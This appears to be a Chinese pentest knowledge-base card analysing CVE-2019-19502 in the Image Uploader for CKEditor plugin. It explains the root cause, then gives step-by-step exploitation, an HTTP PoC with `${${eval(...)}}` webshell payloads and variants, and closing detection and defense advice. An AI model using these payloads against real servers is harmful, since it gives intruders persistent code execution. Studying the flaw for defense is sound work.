---
id: web-php-rce-imageuploader-pluginconfig-newpath-interpolation-getshell
title: Image Uploader for CKEditor 后台 newpath 写插件配置：双引号 ${} 嵌套插值注入 getshell（CVE-2019-19502）
type: scenario
domain: web
path: web/php/rce
technique: imageuploader-pluginconfig-newpath-double-quote-interpolation-injection
tags:
- php
- ckeditor
- imageuploader
- plugin
- file-write
- code-injection
- variable-interpolation
- webshell
- rce
- cve-2019-19502
cve:
- CVE-2019-19502
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V949
  verified_at: '2026-11-18T03:49:06+08:00'
  notes: 已对照原文与 19 张图片核对：newpath 经 FILTER_SANITIZE_STRING 后拼入双引号模板并由 fwrite 追加写 pluginconfig.php（图17 源码逐行吻合），${{${eval($_POST[123])}}} 双引号嵌套插值机制描述正确，图18 POST 123=phpinfo() 回显 PHP 5.4.16，图19 蚁剑连接成功，路径与 PoC 与原文一致。CVE-2019-19502 为原文作者事后引用、未独立核实，已在卡内注明；原文未给受影响版本，未设 affected_versions。dedup 非同链。
url: /docs/web/php/rce/web-php-rce-imageuploader-pluginconfig-newpath-interpolation-getshell/
draft: false
kb_aliases:
- 2015 Image Uploader for CKEditor getshell
- CVE-2019-19502
- pluginconfig.php 配置写入代码执行
- newpath 参数代码注入
- PHP 双引号嵌套插值 RCE
---

## 一句话结论

Image Uploader for CKEditor 插件把 POST 参数 `newpath` 经 `filter_input(INPUT_POST, 'newpath', FILTER_SANITIZE_STRING)` 处理后，原样拼进双引号 PHP 字符串模板，并用 `fwrite` 追加写回 `pluginconfig.php`；默认会被 HTML 实体化的引号无法闭合字符串，但 `FILTER_SANITIZE_STRING` 不过滤 `${}`，因此提交 `newpath=${${eval($_POST[123])}}` 即可在配置文件被解析时执行任意 PHP，随后用参数 `123` 作为一句话载荷入口 getshell。

## 原理

- **前置凭据来自配置文件本身**：该插件不连数据库，后台账号密码以 `$username`、`$password` 明文硬编码在 `pluginconfig.php` 中。源码泄露（如 `.git` 目录暴露）、备份文件或任意文件读取拿到该文件即可登录插件后台；登录态仅以 `$_SESSION['username']` 是否存在判断。
- **写入点**：更新上传目录的代码在 `isset($_POST["newpath"])` 时执行 `$newpath = filter_input(INPUT_POST, 'newpath', FILTER_SANITIZE_STRING);`，随后把 `$newpath` 拼进一段 PHP 代码模板：

  ```php
  $data = '
  $useruploadfolder = "'.$newpath.'";
  ...
  ';
  $fp = fopen(__DIR__ . '/pluginconfig.php', 'a');
  fwrite($fp, $data);
  ```

  即恶意值被写进 `$useruploadfolder = "...";` 的双引号字符串中，追加保存到 `pluginconfig.php`。
- **为什么引号闭合走不通**：`FILTER_SANITIZE_STRING` 默认会把单/双引号编码成 HTML 实体（如 `&#34;`），payload 里的 `"` 无法用于闭合字符串，`';eval(...);//` 一类常规配置注入失效。
- **为什么 `${}` 能绕过**：PHP 双引号字符串支持 `${...}` 插值语法，花括号内可以再嵌套 `${...}` 表达式，且求值发生在字符串解析阶段。payload 写成 `newpath=${${eval($_POST[123])}}` 后，配置文件内容变为 `$useruploadfolder = "${${eval($_POST[123])}}";`；当 `pluginconfig.php` 被访问或被其他插件页面 `include` 时，内层表达式 `eval($_POST[123])` 随插值求值执行。`$`、`{`、`}`、`(`、`)` 都不在 `FILTER_SANITIZE_STRING` 的清理范围，且无需闭合引号，绕过成立。
- **为什么危害是完整 RCE**：写入的表达式常驻配置文件，之后每次请求携带 `123` 参数都会执行任意 PHP 代码，可被蚁剑等工具当作一句话木马使用；演示目标 PHP 5.4.16 / Apache，文件目录可写（`fwrite` 成功）。

## 触发条件

- 目标部署 Image Uploader for CKEditor 插件（存在 `plugins/imageuploader/pluginconfig.php` 与 `loginindex.php` 登录页）。
- 攻击者持有插件后台登录态（`$_SESSION['username']`）；实战中该文件硬编码 `$username`/`$password`，拿到源码或文件内容即可登录。
- 插件目录/配置文件对 Web 进程可写。
- PHP 版本支持双引号内 `${...}` 表达式插值（演示目标为 PHP 5.4；PHP 8.2 起该语法弃用）。

## 利用步骤

1. 探测 `/plugins/imageuploader/loginindex.php`（页面标题为 2015 Image Uploader for CKEditor）；通过源码泄露等途径读取 `pluginconfig.php` 中的硬编码账号密码并登录，获得 `$_SESSION['username']`。
2. 携带会话向处理 `newpath` 的插件端点提交恶意上传目录值：

   ```http
   POST /plugins/imageuploader/pluginconfig.php HTTP/1.1
   Host: target
   Cookie: PHPSESSID=<已登录会话>
   Content-Type: application/x-www-form-urlencoded

   newpath=${${eval($_POST[123])}}
   ```

3. 服务端把 payload 追加写入 `pluginconfig.php`，新增一行形如 `$useruploadfolder = "${${eval($_POST[123])}}";` 的配置。
4. 请求 `pluginconfig.php` 并携带 `123` 参数验证代码执行：

   ```http
   POST /plugins/imageuploader/pluginconfig.php HTTP/1.1
   Host: target
   Content-Type: application/x-www-form-urlencoded

   123=phpinfo();
   ```

   页面回显 phpinfo，证明字符串插值触发了 eval。
5. 把 `123` 替换为蚁剑/菜刀的一句话载荷（或直接提交任意 PHP 语句）持续执行；以 `pluginconfig.php` 为 shell 地址、`123` 为密码参数即可用蚁剑管理目标文件（演示连接成功）。

## PoC

```http
# 1) 写入恶意配置（需后台会话）
POST /plugins/imageuploader/pluginconfig.php HTTP/1.1
Cookie: PHPSESSID=<session>
Content-Type: application/x-www-form-urlencoded

newpath=${${eval($_POST[123])}}

# 2) 触发执行
POST /plugins/imageuploader/pluginconfig.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

123=phpinfo();

# 3) 蚁剑连接：URL 指向 pluginconfig.php，密码参数 123
```

## 变体与关联

- **插值形式变体**：`${${system('id')}}`、`${${assert($_POST[x])}}`、`${${file_put_contents(...)}}` 等皆可；只要写入点处于双引号字符串内且 `${}` 未被过滤，就可在字符串解析期执行表达式。
- **同类"双引号二次解析"配置写入**：DouPHP 重装时把 `${file_put_contents(...)}` 写进 `config.php` 双引号字符串，见 [[web-php-rce-douphp-config-reinstall-file-put-contents]]；同类后台配置 fwrite 写马还有 PHPYUN（[[web-php-rce-phpyun-backend-config-index-fwrite-webshell]]）与 HyBBS 插件模板名闭合单引号注入 `conf.php`（[[web-php-rce-hybbs-plugin-template-name-code-injection-conf-php]]），后两者分别依赖引号闭合/其他过滤绕过，与本卡的 `${}` 插值路径不同。
- **关联前置**：开发站 `.git` 目录暴露还原源码可快速定位该插件与硬编码凭据，见 [[pentest-recon-git-directory-exposure-source-recovery]]；ThinkPHP 报错页会泄露站点绝对路径，辅助确认插件目录。
- **同插件其他入口**：该插件自带上传接口（`imgupload.php`）只允许 jpg/png/jpeg/gif/ico 白名单；配套 kcfinder 若存在，上传 `.htaccess` 可能被外层 `.htaccess` 规则覆盖失效，均不可作为稳定 getshell 路径。
- **CVE 归属说明**：CVE-2019-19502 为原文作者事后检索发现并引用的编号（原文链接 visat.me/security/cve-2019-19502），本卡沿用原文，未独立核实官方公告与受影响版本区间；原文未给出受影响版本。

## 检测与防御

- **检测（请求）**：访问 `pluginconfig.php` 的 POST 请求中 `newpath` 含 `${`、`{` 嵌套、`eval`/`phpinfo`/`assert`/`system` 等特征；随后同一文件被带自定义参数（如 `123`）反复请求，参数内容为 PHP 代码；后台登录后短时间内出现"登录 → 改上传路径 → 访问配置"的连续行为。
- **检测（文件）**：`pluginconfig.php` 被异常追加写入，文件内出现 `${`、`$ {`、`eval(`、非 ASCII 变量等；插件目录文件大小/修改时间异常变化；文件完整性监控告警。
- **防御**：停用或升级该插件；删除硬编码账号密码并强制口令；写入配置时对值做白名单/字符集校验（拒绝 `$`、`{`、`}` 等插值元字符），不要用双引号模板拼接用户输入，改用 `var_export()`/常量或转义后以单引号写入；`pluginconfig.php` 等配置文件对 Web 进程只读；对插件目录禁止直接访问 PHP（Nginx `location` 限制）或整体下线；WAF 拦截含 `${` 的参数。
